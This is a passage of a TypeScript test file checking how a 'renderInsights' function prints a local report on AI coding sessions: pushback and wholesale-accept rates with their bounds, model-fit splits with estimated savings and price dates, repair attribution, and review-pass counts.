        sections: {
          judgement_signals: { enabled: true, repair_attribution: { sessions: 7, split } },
        },
      },
      WIDE,
    ).join("\n");
    expect(out).toContain("Repair-heavy sessions: 7, read as");
  });

  it("refuses a denominator no real window reaches rather than printing exponential notation", () => {
    const out = draw({ sessions: 1e21, split: { context: 1e21, model: 0, task_difficulty: 0 } });
    expect(out).not.toContain("e+");
  });
});

describe("renderInsights: the model signals of a local report", () => {
  const split = { fit: 2, over_provisioned: 1, under_powered: 1 };
  const priced = {
    basis: "API list-price equivalent, estimated upper bound",
    savings: [{ model: "claude-sonnet-5-5", usd: 3, sessions: 2 }],
    unpriced: 1,
    price_data: { as_of: "2026-12-04", stale: false },
  };
  const draw = (judgement_signals: unknown) =>
    renderInsights(normalize({ sections: { judgement_signals } }, { local: true }), WIDE).join(
      "\n",
    );
  const fitted = (extra: object, p: object = priced) => ({
    enabled: true,
    model_fit: {
      value: 0.5,
      unit: "share",
      sessions: 4,
      split,
      ...extra,
      priced: p,
    },
  });

  it("says there is no token usage yet, which is not the same as needing labels", () => {
    const out = draw({ enabled: true, unavailable: { model_fit: "no_usage" } });
    expect(out).toContain("Model-fit rate: no token usage in the local log yet");
    expect(out).not.toContain("classifier");
  });

  it("prints sessions that could not be judged beside the split, only when reported", () => {
    expect(draw(fitted({ undecided: 3 }))).toMatch(/Not judged\s+3/);
    expect(draw(fitted({}))).not.toContain("Not judged");
    expect(draw(fitted({ undecided: 0 }))).toMatch(/Not judged\s+0/);
  });

  it("counts the sessions core left out as not judged, so the rows add up to the heading", () => {
    const one = { fit: 1, over_provisioned: 0, under_powered: 0 };
    const out = draw(fitted({ sessions: 1, split: one, undecided: 0, unsized: 2 }));
    expect(out).toContain("Model fit, split: 3 sessions");
    expect(out).toMatch(/Not judged\s+2/);
    expect(draw(fitted({ sessions: 1, split: one, undecided: 1, unsized: 2 }))).toMatch(
      /Not judged\s+3/,
    );
    // A report from before the count existed still says what it can.
    const old = draw(fitted({ sessions: 1, split: one, undecided: 1 }));
    expect(old).toContain("Model fit, split: 1 complete session");
    expect(old).toMatch(/Not judged\s+1/);
    expect(draw(fitted({ sessions: 1, split: one, undecided: 0, unsized: 0 }))).toContain(
      "Model fit, split: 1 session\n",
    );
  });

  it("draws the savings with the basis beside them and the date of the prices", () => {
    const out = draw(fitted({}));
    expect(out).toContain("Could have run cheaper");
    expect(out).toContain("claude-sonnet-5-5");
    expect(out).toContain("list-price equivalent, estimated upper bound");
    expect(out).toContain("Prices as of 2026-12-04");
    expect(out).not.toContain("out of date");
  });

  it("says the prices are old once they are stale", () => {
    const out = draw(fitted({}, { ...priced, price_data: { as_of: "2026-01-01", stale: true } }));
    expect(out).toContain("Prices as of 2026-01-01, out of date");
  });

  it("counts the sessions a cheaper model would have served but that have no price", () => {
    expect(draw(fitted({}))).toContain(
      "1 session(s) with a cheaper model that was enough have no price",
    );
    expect(draw(fitted({}, { ...priced, unpriced: 0 }))).not.toContain("have no price");
    const { unpriced: _drop, ...without } = priced;
    expect(draw(fitted({}, without))).not.toContain("have no price");
  });

  it("does not print a count too large to be one as a number", () => {
    const out = draw(fitted({}, { ...priced, unpriced: 1e300 }));
    expect(out).not.toContain("e+300");
  });

  it("prints no price line when the block gave no usable date", () => {
    const out = draw(fitted({}, { ...priced, price_data: { as_of: "soon", stale: false } }));
    expect(out).not.toContain("Prices as of");
  });
});

describe("renderInsights: sessions with a prompt the local classifier did not label", () => {
  const draw = (judgement_signals: unknown, local = true) =>
    renderInsights(normalize({ sections: { judgement_signals } }, { local }), WIDE).join("\n");
  const signals = (extra: object) => ({
    enabled: true,
    pushback_rate: {
      value: 0.25,
      unit: "share",
      sessions: 4,
      with_pushback: 1,
      with_unlabeled: 2,
    },
    wholesale_accept: {
      value: 0.5,
      unit: "share",
      sessions: 4,
      unchallenged: 2,
      with_unlabeled: 1,
    },
    ...extra,
  });

  it("names the direction each rate can be wrong in, and how many sessions could move it", () => {
    const out = draw(signals({}));
    expect(out).toMatch(/Pushback rate \(lower bound\)\s+25%/);
    expect(out).toMatch(/Wholesale-accept rate \(upper bound\)\s+50%/);
    expect(out).toContain("Pushback rate: 2 sessions have a prompt without a local label");
    expect(out).toContain("Wholesale-accept rate: 1 session has a prompt without a local label");
    const flat = out.replace(/\s+/g, " ");
    expect(flat).toContain("so the value is a lower bound");
    expect(flat).toContain("so the value is an upper bound");
  });

  it("leaves the label plain when every counted session was fully labeled", () => {
    const out = draw(
      signals({
        pushback_rate: { value: 0.25, unit: "share", with_unlabeled: 0 },
        wholesale_accept: { value: 0.5, unit: "share" },
      }),
    );
    expect(out).not.toContain("bound");
    expect(out).not.toContain("without a local label");
  });

  it("does not read the count from a backend's report", () => {
    expect(draw(signals({}), false)).not.toContain("bound");
  });

  it("says how many more repair-heavy sessions the unlabeled prompts could hide", () => {
    const attribution = {
      sessions: 3,
      with_unlabeled: 2,
      split: { context: 1, model: 1, task_difficulty: 1 },
    };
    expect(draw({ enabled: true, repair_attribution: attribution }).replace(/\s+/g, " ")).toContain(
      "Up to 2 more sessions could be repair-heavy: they have a prompt without a local label",
    );
    expect(
      draw({ enabled: true, repair_attribution: { ...attribution, with_unlabeled: 0 } }),
    ).not.toContain("Up to");
  });

  it("drops a count that is not a whole number", () => {
    const bad = { value: 0.25, unit: "share", with_unlabeled: -1 };
    expect(draw(signals({ pushback_rate: bad }))).not.toContain("lower bound");
  });
});

describe("renderInsights: review pass", () => {
  const draw = (judgement_signals: Record<string, unknown>, local = true) =>
    renderInsights(
      normalize(
        { sections: { judgement_signals: { enabled: true, ...judgement_signals } } },
        { local },
      ),
      WIDE,
    )
      .join(" ")
      .replace(/\s+/g, " ");
  const coverage = (review_pass?: unknown) => ({
    verification_coverage: { value: 0.75, unit: "share", review_pass },
  });

  it("prints the reviewed sessions over the sessions that could show a review", () => {
    expect(draw(coverage({ sessions: 4, reviewed: 1 }))).toContain(
      "Review pass: at least 1 of 4 sessions with an AI edit from pheebs 0.8.0 or later ran a recognized reviewer (code-reviewer) after an edit. Other reviewers are not counted.",
    );
    expect(draw(coverage({ sessions: 4, reviewed: 4 }))).toContain("Review pass: 4 of 4 sessions");
    const none = draw(coverage({ sessions: 1, reviewed: 0 }));
    expect(none).toContain(
      "Review pass: no recognized reviewer (code-reviewer) seen after an edit in 1 session with an AI edit from pheebs 0.8.0 or later. Other reviewers are not counted.",
    );
    expect(none).not.toMatch(/\b0 of/);
  });

  it("prints one reason line, and no count, when it was not measured", () => {
    const out = draw(coverage());
    expect(out.match(/Review pass/g)).toHaveLength(1);
    expect(out).toContain("Review pass: not measured, no session with an AI edit");
    expect(out).not.toMatch(/\b0 of/);
  });

  it("says nothing about it when coverage itself is missing, or the report is a backend's", () => {
    expect(draw({ unavailable: { verification_coverage: "insufficient_data" } })).not.toContain(
      "Review pass",
    );
    expect(draw(coverage({ sessions: 4, reviewed: 1 }), false)).not.toContain("Review pass");
  });
});
